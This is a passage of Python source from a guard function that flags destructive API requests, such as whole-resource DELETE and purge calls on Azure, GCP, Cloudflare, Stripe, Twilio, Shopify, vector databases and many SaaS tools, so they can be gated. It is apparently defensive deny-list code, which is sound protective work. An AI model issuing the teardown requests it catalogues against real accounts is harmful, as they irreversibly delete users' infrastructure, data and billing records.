        # lowercase schema resources stay allowed.
        if delete and len(segments) == 3 \
                and segments[:2] == ["v1", "schema"] \
                and segments[2][:1].isupper():
            return True
        # Chroma (8000): DELETE .../collections/<name> under
        # the /api/v1 or /api/v2 prefix drops the collection.
        if delete and len(segments) >= 4 \
                and segments[:2] in (["api", "v1"], ["api", "v2"]) \
                and segments[-2] == "collections" \
                and shaped("8000", "chroma"):
            return True
        # Milvus: POST /v2/vectordb/collections/drop names the
        # collection in the body; the endpoint is specific
        # enough on any host. The deprecated v1 form
        # /v1/vector/collections/drop still drops.
        if method == "POST" \
                and segments in (["v2", "vectordb", "collections",
                                  "drop"],
                                 ["v1", "vector", "collections",
                                  "drop"]):
            return True
        # Solr (8983): the admin collections DELETE action,
        # a core UNLOAD that deletes the index or data dir,
        # and an update deleting every document (*:*).
        if shaped("8983", "solr") and len(segments) >= 2 \
                and segments[0] == "solr":
            params = query.lower()
            if segments[1:] == ["admin", "collections"] \
                    and "action=delete" in params:
                return True
            if segments[1:] == ["admin", "cores"] \
                    and "action=unload" in params \
                    and ("deleteindex=true" in params
                         or "deletedatadir=true" in params):
                return True
            if method == "POST" and len(segments) == 3 \
                    and segments[2] == "update" \
                    and _SOLR_DELETE_ALL_RE.search(stage):
                return True
        # CouchDB (5984): DELETE /<db> drops the database;
        # DELETE /<db>/<doc> is one document.
        if delete and len(segments) == 1 \
                and not segments[0].startswith("_") \
                and shaped("5984", "couchdb"):
            return True
        # ArangoDB (8529): DELETE _api/database/<name> or
        # _api/collection/<name>, and a collection truncate.
        if shaped("8529", "arango", "arangodb"):
            if delete and len(segments) >= 3 \
                    and segments[-3] == "_api" \
                    and segments[-2] in ("database", "collection"):
                return True
            if method == "PUT" and len(segments) >= 4 \
                    and segments[-4] == "_api" \
                    and segments[-3] == "collection" \
                    and segments[-1] == "truncate":
                return True
        # Portainer (9443): DELETE /api/stacks/<id> removes
        # the stack with its containers and networks.
        # Reads and deleting an endpoint connection (the
        # workloads keep running) stay allowed.
        if delete and len(segments) == 3 \
                and segments[:2] == ["api", "stacks"] \
                and shaped("9443", "portainer"):
            return True
        # Stitch has no CLI; teardown is the Connect API:
        # DELETE /v4/sources/<id> deletes the data source
        # and DELETE /v4/destinations/<id> deletes the
        # destination (pausing or deleting its mapped
        # sources). Reads stay allowed, as does the same
        # path shape on a generic host.
        if delete and len(segments) == 3 \
                and segments[0] == "v4" \
                and segments[1] in ("sources", "destinations") \
                and "stitchdata" in labels:
            return True
        # Hevo has no CLI either; DELETE
        # /api/v2/pipelines/<id> on a hevodata host
        # permanently deletes the pipeline. Reads stay
        # allowed.
        if delete and len(segments) == 4 \
                and segments[:3] == ["api", "v2", "pipelines"] \
                and "hevodata" in labels:
            return True
        # Airbyte Cloud teardown is API-only (abctl covers
        # the local install): DELETE /v1/connections,
        # sources, destinations, or workspaces /<id> on an
        # airbyte host permanently deletes that resource
        # (a workspace delete takes the rest with it).
        # Reads stay allowed, as does the same path shape
        # on a generic host.
        if delete and len(segments) == 3 \
                and segments[0] == "v1" \
                and segments[1] in ("connections", "sources",
                                    "destinations",
                                    "workspaces") \
                and "airbyte" in labels:
            return True
        # Hightouch has no delete CLI either; DELETE
        # /api/v1/syncs/<id> on a hightouch host deletes
        # the sync. Reads and the same shape on a generic
        # host stay allowed.
        if delete and len(segments) == 4 \
                and segments[:3] == ["api", "v1", "syncs"] \
                and "hightouch" in labels:
            return True
        # Segment teardown is API-only: DELETE /sources,
        # destinations, or warehouses /<id> on a segmentapis
        # host stops that data flow and cannot be undone from
        # the API. Reads, disconnecting a warehouse source,
        # scoped label deletes, and the same path shape on a
        # generic host stay allowed.
        if delete and len(segments) == 2 \
                and segments[0] in ("sources", "destinations",
                                    "warehouses") \
                and "segmentapis" in labels:
            return True
        # Informatica IICS teardown is API-only: DELETE
        # /api/v2/connection, mttask, or workflow /<id> and
        # /batch-mapping/api/v1/dynamictask/<id> on an
        # informaticacloud host (pod paths may carry a
        # leading saas segment) deletes that asset. Reads,
        # scoped config deletes, and the same path shape on
        # a generic host stay allowed.
        informatica = segments[1:] if segments[:1] == ["saas"] \
            else segments
        if delete and "informaticacloud" in labels and (
                (len(informatica) == 4
                 and informatica[:2] == ["api", "v2"]
                 and informatica[2] in ("connection", "mttask",
                                        "workflow"))
                or (len(informatica) == 5
                    and informatica[:4] == ["batch-mapping",
                                            "api", "v1",
                                            "dynamictask"])):
            return True
        # Workato teardown is API-only: DELETE
        # /api/recipes/<id> (Developer API) and
        # /api/managed_users/<id>/recipes/<id> (Embedded
        # API) on a workato host deletes that recipe.
        # Reads, stopping a recipe, and the same path
        # shape on a generic host stay allowed.
        if delete and "workato" in labels and (
                (len(segments) == 3
                 and segments[:2] == ["api", "recipes"])
                or (len(segments) == 5
                    and segments[:2] == ["api",
                                         "managed_users"]
                    and segments[3] == "recipes")):
            return True
        # SnapLogic teardown is API-only: DELETE
        # /api/1/rest/public/assetapi/project/<org>/
        # <space>[/<project>] sends that project or space
        # to the Recycle Bin, disables its tasks, and
        # permanently deletes its Snaplexes; DELETE
        # /api/1/rest/public/apim/<org>/apim/<name>
        # deletes that APIM API. Reads, scoped ACL and
        # group deletes, and the same path shape on a
        # generic host stay allowed.
        if delete and "snaplogic" in labels and (
                (len(segments) in (8, 9)
                 and segments[:6] == ["api", "1", "rest",
                                      "public", "assetapi",
                                      "project"])
                or (len(segments) == 8
                    and segments[:5] == ["api", "1", "rest",
                                         "public", "apim"]
                    and segments[6] == "apim")):
            return True
        # Boomi teardown is API-only: DELETE
        # /api/rest/v1/<accountId>/Atom/<id> or
        # Environment/<id> on a boomi host deletes that
        # runtime or environment; Boomi also accepts the
        # delete as a GET with ?method=DELETE, so that
        # spelling gates too. Component has no DELETE
        # operation, and scoped attachment detach deletes
        # and reads stay allowed.
        if "boomi" in labels and len(segments) == 6 \
                and segments[:3] == ["api", "rest", "v1"] \
                and segments[4].lower() in ("atom",
                                            "environment") \
                and (delete
                     or "method=delete" in query.lower()):
            return True
        # MuleSoft teardown through the Anypoint APIs:
        # DELETE /exchange/api/v2/assets/<group>/<asset>
        # [/version] erases that Exchange asset,
        # /hybrid/api/v1/applications/<id> deletes the
        # hybrid application, and /apiplatform/repository/
        # v2/organizations/<org>/apis/<id> deletes that
        # API, all on a mulesoft host. Scoped asset page
        # and resource deletes, contract and tier deletes,
        # reads, and the same shapes on a generic host
        # stay allowed.
        if delete and "mulesoft" in labels and (
                (len(segments) in (6, 7)
                 and segments[:4] == ["exchange", "api",
                                      "v2", "assets"])
                or (len(segments) == 5
                    and segments[:4] == ["hybrid", "api",
                                         "v1",
                                         "applications"])
                or (len(segments) == 7
                    and segments[:4] == ["apiplatform",
                                         "repository", "v2",
                                         "organizations"]
                    and segments[5] == "apis")):
            return True
        # Celigo integrator.io teardown is API-only:
        # DELETE /v1/connections, flows, integrations,
        # exports, or imports /<id> on an integrator host
        # sends that resource to the recycle bin and stops
        # its executions. Reads, recycle-bin restores,
        # scoped state and lookup-cache data deletes, and
        # the same path shape on a generic host stay
        # allowed.
        if delete and len(segments) == 3 \
                and segments[0] == "v1" \
                and segments[1] in ("connections", "flows",
                                    "integrations",
                                    "exports", "imports") \
                and "integrator" in labels:
            return True
        # Kong Konnect teardown is API-only: DELETE
        # /v2/control-planes/<id> removes that gateway
        # control plane and DELETE /v1/mesh/control-planes/
        # <id> removes the mesh global control plane with
        # its zones, both on a konghq host. Reads, scoped
        # system-account deletes, and the same path shapes
        # on a generic host stay allowed.
        if delete and "konghq" in labels and (
                (len(segments) == 3
                 and segments[:2] == ["v2", "control-planes"])
                or (len(segments) == 4
                    and segments[:3] == ["v1", "mesh",
                                         "control-planes"])):
            return True
        # Apigee teardown is API-only: DELETE
        # /v1/organizations/<org>/environments/<env>
        # removes that environment and DELETE
        # /v1/organizations/<org>/apis/<api> removes the
        # API proxy with every endpoint, policy, and
        # revision, both on an apigee host. Reads, scoped
        # revision and envgroup-attachment deletes, and
        # the same path shapes on a generic host stay
        # allowed.
        if delete and len(segments) == 5 \
                and segments[:2] == ["v1", "organizations"] \
                and segments[3] in ("environments", "apis") \
                and any("apigee" in label for label in labels):
            return True
        # Tyk teardown is API-only: DELETE /api/apis/<id>,
        # /api/apis/oas/<id>, and /api/apis/streams/<id> on
        # a tyk host (Dashboard) deletes that API, and the
        # Gateway forms DELETE /tyk/apis/<id> and
        # /tyk/apis/oas/<id> carry a distinctive prefix, so
        # they gate on any host. Reads, scoped OAuth client
        # and cache deletes, and the bare Dashboard shape
        # on a generic host stay allowed.
        if delete and (
                ("tyk" in labels and (
                    (len(segments) == 3
                     and segments[:2] == ["api", "apis"])
                    or (len(segments) == 4
                        and segments[:2] == ["api", "apis"]
                        and segments[2] in ("oas", "streams"))))
                or (len(segments) == 3
                    and segments[:2] == ["tyk", "apis"])
                or (len(segments) == 4
                    and segments[:3] == ["tyk", "apis",
                                         "oas"])):
            return True
        # Gravitee APIM teardown is API-only: DELETE
        # /management/organizations/<org>/environments/
        # <env>/apis/<api> and the v4 form with /v4/ before
        # apis delete that API. The management prefix is
        # distinctive and APIM is usually self-hosted, so
        # this gates on any host. Reads, scoped plan
        # deletes, and bare /apis/<id> shapes stay allowed.
        if delete and (
                (len(segments) == 7
                 and segments[0] == "management"
                 and segments[1] == "organizations"
                 and segments[3] == "environments"
                 and segments[5] == "apis")
                or (len(segments) == 8
                    and segments[0] == "management"
                    and segments[1] == "organizations"
                    and segments[3] == "environments"
                    and segments[5] == "v4"
                    and segments[6] == "apis")):
            return True
        # Azure API Management teardown through ARM:
        # DELETE .../providers/Microsoft.ApiManagement/
        # service/<name> on a management host deletes the
        # whole service (the REST spelling of az apim
        # delete), and DELETE .../Microsoft.ApiManagement/
        # locations/<loc>/deletedservices/<name> purges a
        # soft-deleted service for good. The provider
        # segment is distinctive; the management host
        # check keeps the same shape on a generic host
        # allowed. Scoped apis/<api> deletes under the
        # service and reads stay allowed, matching the
        # az apim api delete control.
        low_segments = [seg.lower() for seg in segments]
        if delete and labels[:1] == ["management"] and (
                (len(segments) == 8
                 and low_segments[0] == "subscriptions"
                 and low_segments[2] == "resourcegroups"
                 and low_segments[4] == "providers"
                 and low_segments[5]
                 == "microsoft.apimanagement"
                 and low_segments[6] == "service")
                or (len(segments) == 8
                    and low_segments[0] == "subscriptions"
                    and low_segments[2] == "providers"
                    and low_segments[3]
                    == "microsoft.apimanagement"
                    and low_segments[4] == "locations"
                    and low_segments[6] in (
                        "deletedservice",
                        "deletedservices"))):
            return True
        # Azure Front Door profile teardown through ARM:
        # DELETE .../providers/Microsoft.Cdn/profiles/
        # <name> on a management host deletes the whole
        # Standard/Premium/CDN profile with every endpoint,
        # origin, and custom domain (the REST spelling of
        # az afd profile delete). Scoped endpoint deletes
        # under the profile, reads, and the same shape on a
        # generic host stay allowed.
        if delete and labels[:1] == ["management"] \
                and len(segments) == 8 \
                and low_segments[0] == "subscriptions" \
                and low_segments[2] == "resourcegroups" \
                and low_segments[4] == "providers" \
                and low_segments[5] == "microsoft.cdn" \
                and low_segments[6] == "profiles":
            return True
        # Azure Application Gateway teardown through ARM:
        # DELETE .../providers/Microsoft.Network/
        # applicationGateways/<name> on a management host
        # deletes the whole gateway with its listeners,
        # backend pools, and routing rules (the REST
        # spelling of az network application-gateway
        # delete). Scoped listener deletes under the
        # gateway, reads, and the same shape on a generic
        # host stay allowed.
        if delete and labels[:1] == ["management"] \
                and len(segments) == 8 \
                and low_segments[0] == "subscriptions" \
                and low_segments[2] == "resourcegroups" \
                and low_segments[4] == "providers" \
                and low_segments[5] == "microsoft.network" \
                and low_segments[6] == "applicationgateways":
            return True
        # Azure Firewall teardown through ARM: DELETE
        # .../providers/Microsoft.Network/azureFirewalls/
        # <name> on a management host deletes the whole
        # firewall, and .../firewallPolicies/<name>
        # deletes the whole firewall policy (the REST
        # spellings of the az network firewall deletes).
        # Scoped rule-collection deletes under either,
        # reads, and the same shapes on a generic host
        # stay allowed.
        if delete and labels[:1] == ["management"] \
                and len(segments) == 8 \
                and low_segments[0] == "subscriptions" \
                and low_segments[2] == "resourcegroups" \
                and low_segments[4] == "providers" \
                and low_segments[5] == "microsoft.network" \
                and low_segments[6] in ("azurefirewalls",
                                        "firewallpolicies"):
            return True
        # Azure Bastion, NAT gateway, virtual network
        # gateway, ExpressRoute circuit, Virtual WAN,
        # virtual hub, hub gateway, and Traffic Manager
        # profile and DNS zone teardown through
        # ARM: DELETE .../providers/Microsoft.Network/
        # bastionHosts/<name> on a management host deletes
        # the whole Bastion host, .../natGateways/<name>
        # the whole NAT gateway,
        # .../virtualNetworkGateways/<name> the whole
        # VPN/ExpressRoute gateway,
        # .../expressRouteCircuits/<name> the whole
        # circuit, .../virtualWans/<name> the whole
        # Virtual WAN, .../virtualHubs/<name> the whole
        # virtual hub, and .../vpnGateways/<name> or
        # .../expressRouteGateways/<name> the whole hub
        # gateway, .../trafficmanagerprofiles/<name>
        # the whole Traffic Manager profile,
        # .../networkInterfaces/<name> the NIC with its
        # IP reservations, and
        # .../publicIPAddresses/<name> the public
        # address itself back to the pool (the REST
        # spellings of the az network bastion / nat
        # gateway / vnet-gateway / express-route / vwan /
        # vhub / vpn-gateway / traffic-manager profile /
        # nic / public-ip deletes). Scoped subresource
        # deletes under any
        # of them, reads, and the same shapes on a generic
        # host stay allowed.
        if delete and labels[:1] == ["management"] \
                and len(segments) == 8 \
                and low_segments[0] == "subscriptions" \
                and low_segments[2] == "resourcegroups" \
                and low_segments[4] == "providers" \
                and low_segments[5] == "microsoft.network" \
                and low_segments[6] in ("bastionhosts",
                                        "natgateways",
                                        "virtualnetwork"
                                        "gateways",
                                        "expressroute"
                                        "circuits",
                                        "virtualwans",
                                        "virtualhubs",
                                        "vpngateways",
                                        "expressroute"
                                        "gateways",
                                        "trafficmanager"
                                        "profiles",
                                        "dnszones",
                                        "privatednszones",
                                        "networkinterfaces",
                                        "publicipaddresses"):
            return True
        # Azure domain registration teardown through ARM:
        # DELETE .../providers/Microsoft.DomainRegistration/
        # domains/<name> on a management host deletes the
        # registered domain itself, not a DNS zone or a
        # hostname binding. Reads, scoped custom-domain
        # binding deletes, and the same shape on a generic
        # host stay allowed. The GCP registrations delete
        # stays allowed too: it only succeeds on dead
        # registrations.
        if delete and labels[:1] == ["management"] \
                and len(segments) == 8 \
                and low_segments[0] == "subscriptions" \
                and low_segments[2] == "resourcegroups" \
                and low_segments[4] == "providers" \
                and low_segments[5] \
                == "microsoft.domainregistration" \
                and low_segments[6] == "domains":
            return True
        # Azure snapshot, managed image, disk, and VM
        # teardown through ARM: DELETE .../providers/
        # Microsoft.Compute/snapshots/<name>,
        # .../images/<name>, .../disks/<name>, or
        # .../virtualMachines/<name> on a management
        # host deletes the recovery point, machine
        # image, primary disk copy, or VM itself (the
        # REST spellings of the az snapshot/image/disk/
        # vm deletes; attached disks follow their delete
        # options). Scoped subresource deletes, reads,
        # and the same shapes on a generic host stay
        # allowed.
        if delete and labels[:1] == ["management"] \
                and len(segments) == 8 \
                and low_segments[0] == "subscriptions" \
                and low_segments[2] == "resourcegroups" \
                and low_segments[4] == "providers" \
                and low_segments[5] == "microsoft.compute" \
                and low_segments[6] in ("snapshots", "images",
                                        "disks",
                                        "virtualmachines"):
            return True
        # Azure Compute Gallery version teardown through
        # ARM: DELETE .../providers/Microsoft.Compute/
        # galleries/<g>/images/<d>/versions/<v> deletes
        # the image version itself (permanent when soft
        # delete is off or bypassSoftDelete=true), and
        # .../galleries/<g>/applications/<a>/versions/<v>
        # deletes a VM Apps version with no soft-delete
        # recovery. Empty gallery/definition deletes,
        # reads, and the same shapes on a generic host
        # stay allowed.
        if delete and labels[:1] == ["management"] \
                and len(segments) == 12 \
                and low_segments[0] == "subscriptions" \
                and low_segments[2] == "resourcegroups" \
                and low_segments[4] == "providers" \
                and low_segments[5] == "microsoft.compute" \
                and low_segments[6] == "galleries" \
                and low_segments[8] in ("images",
                                        "applications") \
                and low_segments[10] == "versions":
            return True
        # GCP snapshot and image teardown through the
        # Compute API: DELETE /compute/v1/projects/<p>/
        # global/snapshots/<name>, .../global/images/
        # <name>, or .../global/machineImages/<name> on
        # a googleapis host deletes the recovery point
        # or machine image itself, and
        # .../global/addresses/<name> or
        # .../global/forwardingRules/<name> releases
        # the reserved global address or deletes the
        # load-balancer entrypoint (the REST spellings
        # of the gcloud compute deletes). Reads and the
        # same shapes on a generic host stay allowed.
        if delete and "googleapis" in labels \
                and len(segments) == 7 \
                and segments[:2] == ["compute", "v1"] \
                and segments[2] == "projects" \
                and segments[4] == "global" \
                and segments[5] in ("snapshots", "images",
                                    "machineImages",
                                    "instanceTemplates",
                                    "addresses",
                                    "forwardingRules"):
            return True
        # Regional spelling of the same template
        # teardown: DELETE /compute/v1/projects/<p>/
        # regions/<r>/instanceTemplates/<name>, the
        # regional disk form .../regions/<r>/disks/
        # <name> (the REST spelling of gcloud compute
        # disks delete --region), and the regional
        # address and forwarding-rule forms
        # .../regions/<r>/addresses/<name> and
        # .../regions/<r>/forwardingRules/<name>.
        if delete and "googleapis" in labels \
                and len(segments) == 8 \
                and segments[:2] == ["compute", "v1"] \
                and segments[2] == "projects" \
                and segments[4] == "regions" \
                and segments[6] in ("instanceTemplates",
                                    "disks", "addresses",
                                    "forwardingRules"):
            return True
        # GCP instance and zonal disk teardown through
        # the Compute API: DELETE /compute/v1/projects/
        # <p>/zones/<z>/instances/<name> deletes the VM
        # with its auto-delete disks, and .../zones/<z>/
        # disks/<name> deletes the primary disk copy
        # (the REST spellings of the gcloud compute
        # instances/disks deletes). Reads, scoped
        # subresource deletes, and the same shapes on a
        # generic host stay allowed.
        if delete and "googleapis" in labels \
                and len(segments) == 8 \
                and segments[:2] == ["compute", "v1"] \
                and segments[2] == "projects" \
                and segments[4] == "zones" \
                and segments[6] in ("instances", "disks"):
            return True
        # GCP Certificate Authority Service teardown is
        # API-only in this spelling: DELETE /v1/projects/
        # <p>/locations/<l>/caPools/<pool>/
        # certificateAuthorities/<ca> on a privateca host
        # deletes the trust anchor and invalidates what
        # chains to it. Reads, pool deletes (which only
        # succeed once empty), and the same shape on a
        # generic host stay allowed.
        if delete and "privateca" in labels \
                and len(segments) == 9 \
                and segments[0] == "v1" \
                and segments[1] == "projects" \
                and segments[3] == "locations" \
                and segments[5] == "caPools" \
                and segments[7] == "certificateAuthorities":
            return True
        # GCP project teardown through the Resource
        # Manager API: DELETE /v3/projects/<id> on a
        # cloudresourcemanager host shuts the whole
        # project down, the REST spelling of gcloud
        # projects delete. Reads, lien deletes under a
        # project, and the same shape on a generic host
        # stay allowed.
        if delete and "cloudresourcemanager" in labels \
                and len(segments) == 3 \
                and segments[:2] == ["v3", "projects"]:
            return True
        # Cloud Armor and network firewall policy
        # teardown is API-only: DELETE /compute/<version>/
        # projects/<project>/global/securityPolicies/<name>
        # or .../global/firewallPolicies/<name>, and the
        # regional forms with regions/<region> in place of
        # global, on a googleapis host, delete the whole
        # policy (the REST spellings of gcloud compute
        # security-policies / network-firewall-policies
        # delete). Reads, the removeRule POST that deletes
        # one rule, and the same shapes on a generic host
        # stay allowed.
        if delete and "googleapis" in labels and (
                (len(segments) == 7
                 and segments[:2] == ["compute", "v1"]
                 and segments[2] == "projects"
                 and segments[4] == "global"
                 and segments[5] in ("securityPolicies",
                                     "firewallPolicies"))
                or (len(segments) == 8
                    and segments[:2] == ["compute", "v1"]
                    and segments[2] == "projects"
                    and segments[4] == "regions"
                    and segments[6] in ("securityPolicies",
                                        "firewallPolicies"))):
            return True
        # Cloudflare zone teardown is API-only: DELETE
        # /client/v4/zones/<zone_id> on a cloudflare host
        # removes the whole zone with its DNS, WAF, and
        # routing config. Reads, scoped DNS record deletes,
        # cache purges, and the same path shape on a generic
        # host stay allowed.
        if delete and len(segments) == 4 \
                and segments[:3] == ["client", "v4", "zones"] \
                and "cloudflare" in labels:
            return True
        # Cloudflare account-level teardown is API-only:
        # DELETE /client/v4/accounts/<account_id> on a
        # cloudflare host permanently deletes the account
        # with the zones and resources under it, and the
        # account-scoped forms delete the whole app or
        # data surface the gated wrangler CLI forms
        # delete: workers/scripts/<name> (force also
        # deletes Durable Object namespaces),
        # workers/workers/<id>, pages/projects/<name>
        # with every deployment, r2/buckets/<name>,
        # storage/kv/namespaces/<id> with every key,
        # d1/database/<id>, and queues/<id>. Reads,
        # scoped deletes (one DNS record, Pages
        # deployment or domain, worker secret or route,
        # KV key, R2 object), cache purges, and the same
        # path shapes on a generic host stay allowed.
        if delete and "cloudflare" in labels \
                and segments[:3] == ["client", "v4",
                                     "accounts"] and (
                len(segments) == 4
                or (len(segments) == 6
                    and segments[4] == "queues")
                or (len(segments) == 7
                    and segments[4:6] in (
                        ["workers", "scripts"],
                        ["workers", "workers"],
                        ["pages", "projects"],
                        ["r2", "buckets"],
                        ["d1", "database"]))
                or (len(segments) == 8
                    and segments[4:7] == ["storage", "kv",
                                          "namespaces"])):
            return True
        # PaaS project teardown through the vendor REST
        # APIs, the spellings of the gated CLI forms
        # (vercel project rm, netlify sites:delete, heroku
        # apps:destroy, supabase projects delete, fly apps
        # destroy): DELETE /v9/projects/<id> on a vercel
        # host, /api/v1/sites/<id> on a netlify host,
        # /apps/<app> on a heroku host, /v1/projects/<ref>
        # on a supabase host, and /v1/apps/<app> on the Fly
        # Machines API host each delete the whole project,
        # site, or app with its deployments and data.
        # Reads, scoped subresource deletes (one deployment,
        # deploy, dyno, function, or secret), and the same
        # path shapes on a generic host stay allowed.
        if delete and (
                (len(segments) == 3
                 and segments[:2] == ["v9", "projects"]
                 and "vercel" in labels)
                or (len(segments) == 4
                    and segments[:3] == ["api", "v1", "sites"]
                    and "netlify" in labels)
                or (len(segments) == 2
                    and segments[0] == "apps"
                    and "heroku" in labels)
                or (len(segments) == 3
                    and segments[:2] == ["v1", "projects"]
                    and "supabase" in labels)
                or (len(segments) == 3
                    and segments[:2] == ["v1", "apps"]
                    and hostname.endswith(".machines.dev"))):
            return True
        # PostHog teardown is API-only: DELETE
        # /api/organizations/<id> on a posthog host deletes
        # the whole organization and every project and
        # event under it, and DELETE
        # /api/organizations/<id>/projects/<id> deletes the
        # whole project with its events and recordings.
        # Reads, scoped deletes (one person, flag, or
        # member), and the same path shapes on a generic
        # host stay allowed.
        if delete and "posthog" in labels and (
                (len(segments) == 3
                 and segments[:2] == ["api", "organizations"])
                or (len(segments) == 5
                    and segments[:2] == ["api", "organizations"]
                    and segments[3] == "projects")):
            return True
        # Identity-provider teardown is API-only: DELETE
        # /api/v1/tenants/<id> on an auth0 Teams host
        # deletes the whole tenant (users, connections,
        # and actions with it; only Production-tagged
        # tenants are vendor-protected), DELETE
        # /api/v2/clients/<id> on an auth0 tenant host
        # deletes the application and its related
        # configuration, and DELETE /api/v1/apps/<id>
        # on an okta host deletes the (deactivated)
        # application and its login surface. Reads,
        # single-user deletes, session/token revocation,
        # organization-client disassociation, scoped
        # subresource deletes, and the same path shapes
        # on a generic host stay allowed.
        if delete and (
                (len(segments) == 4
                 and segments[:3] == ["api", "v1", "tenants"]
                 and "auth0" in labels)
                or (len(segments) == 4
                    and segments[:3] == ["api", "v2", "clients"]
                    and "auth0" in labels)
                or (len(segments) == 4
                    and segments[:3] == ["api", "v1", "apps"]
                    and ("okta" in labels
                         or hostname.endswith(
                             (".oktapreview.com",
                              ".okta-emea.com"))))):
            return True
        # Stripe teardown is API-only: DELETE
        # /v1/accounts/<id> on a stripe host permanently
        # deletes the Connect managed account (live only
        # at zero balance, which is exactly the accidental
        # teardown state), POST
        # /v2/core/accounts/<id>/close closes the v2
        # account and removes access to it and its
        # associated resources, and DELETE
        # /v1/customers/<id> permanently deletes the
        # customer, immediately cancelling any active
        # subscriptions and removing card details. Reads,
        # immediate subscription cancel (routine billing
        # ops), cancel_at_period_end updates, scoped
        # subresource deletes, and the same path shapes
        # on a generic host stay allowed.
        if "stripe" in labels and (
                (delete and len(segments) == 3
                 and segments[0] == "v1"
                 and segments[1] in ("accounts", "customers"))
                or (method == "POST" and len(segments) == 5
                    and segments[:3] == ["v2", "core",
                                         "accounts"]
                    and segments[4] == "close")):
            return True
        # Twilio and SendGrid teardown is API/CLI-only:
        # POST /2010-04-01/Accounts/<sid>.json with
        # Status=closed on a twilio host permanently
        # closes the subaccount (cannot reopen, releases
        # every phone number in it), DELETE
        # .../Accounts/<sid>/IncomingPhoneNumbers/
        # <PN>.json releases a production number back
        # to the pool for reassignment, and DELETE
        # /v1/Services/<sid> on the messaging host
        # deletes the Messaging Service and, for A2P
        # 10DLC, its campaign, halting US messaging
        # until re-registration. DELETE
        # /v3/subusers/<name> and DELETE
        # /v3/partners/accounts/<id> on a sendgrid host
        # permanently delete that tenant estate (keys,
        # dedicated IPs, billing). Suspended/active
        # subaccount updates, subuser disable, scoped
        # subresource deletes, reads, and the same path
        # shapes on a generic host stay allowed.
        if "twilio" in labels and (
                (method == "POST" and len(segments) == 3
                 and segments[:2] == ["2010-04-01",
                                      "Accounts"]
                 and segments[2].endswith(".json")
                 and re.search(
                     r"status[\"']?\s*[:=]\s*[\"']?closed\b",
                     stage, re.I))
                or (delete and len(segments) == 5
                    and segments[:2] == ["2010-04-01",
                                         "Accounts"]
                    and segments[3]
                    == "IncomingPhoneNumbers"
                    and segments[4].endswith(".json"))
                or (delete and labels[:1] == ["messaging"]
                    and len(segments) == 3
                    and segments[:2] == ["v1",
                                         "Services"])):
            return True
        if delete and "sendgrid" in labels and (
                (len(segments) == 3
                 and segments[:2] == ["v3", "subusers"])
                or (len(segments) == 4
                    and segments[:3] == ["v3", "partners",
                                         "accounts"])):
            return True
        # Mailchimp audience teardown is API-only: DELETE
        # /3.0/lists/<list_id> on a mailchimp host deletes
        # the whole audience with its subscriber history,
        # unsubscribes, complaints, and bounces. Member
        # archive deletes, segment and campaign deletes,
        # reads, and the same path shape on a generic
        # host stay allowed.
        if delete and "mailchimp" in labels \
                and len(segments) == 3 \
                and segments[:2] == ["3.0", "lists"]:
            return True
        # Zendesk bulk teardown is API-only: DELETE
        # /api/v2/organizations/destroy_many irreversibly
        # deletes up to 100 organizations in one call, and
        # DELETE /api/v2/deleted_tickets/destroy_many or
        # /deleted_tickets/<id> permanently purges
        # soft-deleted tickets with no recovery, all on a
        # zendesk host. Soft-delete bulk forms
        # (tickets/destroy_many, restorable), single
        # organization and user deletes, reads, and the
        # same path shapes on a generic host stay allowed.
        if delete and "zendesk" in labels \
                and len(segments) == 4 \
                and segments[:2] == ["api", "v2"] \
                and (segments[2:] == ["organizations",
                                      "destroy_many"]
                     or segments[2] == "deleted_tickets"):
            return True
        # Square and Shopify bulk commerce teardown is
        # API-only: POST /v2/customers/bulk-delete on a
        # squareup host permanently deletes many customer
        # profiles across all locations in one call, and
        # POST /v2/catalog/batch-delete deletes up to 200
        # catalog objects cascading to children and
        # variations. On a myshopify host, an admin
        # GraphQL bulkOperationRunMutation whose inner
        # mutation is productDelete replays permanent
        # product deletion over a staged variables file,
        # wiping the catalog in one request. Single
        # product, customer, and catalog-object deletes
        # (routine catalog hygiene), product archive,
        # bulk query exports, reads, and the same shapes
        # on a generic host stay allowed.
        if method == "POST" and (
                (hostname.endswith((".squareup.com",
                                     ".squareupsandbox.com"))
                 and segments in (["v2", "customers",
                                   "bulk-delete"],
                                  ["v2", "catalog",
                                   "batch-delete"]))
                or (hostname.endswith(".myshopify.com")
                    and len(segments) >= 4
                    and segments[:2] == ["admin", "api"]
                    and segments[-1] in ("graphql.json",
                                         "graphql")
                    and "bulkOperationRunMutation" in stage
                    and "productDelete" in stage)):
            return True
        # Chargebee billing teardown is API-only: POST
        # /api/v2/customers/<id>/delete on a chargebee
        # host deletes the customer and every linked
        # subscription, invoice, and transaction below
        # it, and POST /api/v2/subscriptions/<id>/delete
        # deletes that subscription with its invoices
        # and transactions, both irreversible. Cancel
        # and pause lifecycle forms, clear_personal_data
        # compliance wipes, reads, Paddle archive and
        # subscription-cancel forms, and the same path
        # shapes on a generic host stay allowed.
        if method == "POST" \
                and hostname.endswith(".chargebee.com") \
                and len(segments) == 5 \
                and segments[:2] == ["api", "v2"] \
                and segments[2] in ("customers",
                                    "subscriptions") \
                and segments[4] == "delete":
            return True
        # Gumroad product teardown is API-only: DELETE
        # /v2/products/<id> on api.gumroad.com permanently
        # deletes the product, with no undelete form;
        # PUT .../disable is the reversible unpublish.
        # Disable/enable, scoped offer-code, variant, and
        # custom-field deletes, reads, Lemon Squeezy
        # subscription-cancel and discount/webhook
        # deletes, and the same path shape on a generic
        # host stay allowed.
        if delete and hostname == "api.gumroad.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v2", "products"]:
            return True
        # Linear permanent issue teardown is GraphQL-only:
        # issueDelete(id, permanentlyDelete: true) on
        # api.linear.app skips the 30-day trash grace
        # period and removes the issue with its comments
        # and agent sessions, irreversibly. The flag can
        # ride inline in the mutation or as a variables
        # entry. Plain issueDelete (trash, restorable),
        # permanentlyDelete: false, issueArchive,
        # projectDelete (trash), Asana project and task
        # deletes (30-day Deleted recovery), Notion block
        # trash deletes (restorable), reads, and the same
        # mutation shape on a generic host stay allowed.
        if method == "POST" \
                and hostname == "api.linear.app" \
                and segments == ["graphql"] \
                and "issueDelete" in stage \
                and re.search(
                    r'permanentlyDelete"?\s*[:=]\s*"?true\b',
                    stage):
            return True
        # Monday workspace and board teardown is
        # GraphQL-only: delete_workspace and delete_board
        # mutations on api.monday.com remove the whole
        # workspace or board estate in one request, and
        # board deletion is permanent with no undo form.
        # ClickUp space teardown is API-only: DELETE
        # /api/v2/space/<id> on api.clickup.com deletes
        # the top container under the workspace, cascading
        # its folders, lists, and tasks. Archive forms,
        # item and task deletes, narrower ClickUp folder
        # and list deletes, reads, and the same shapes on
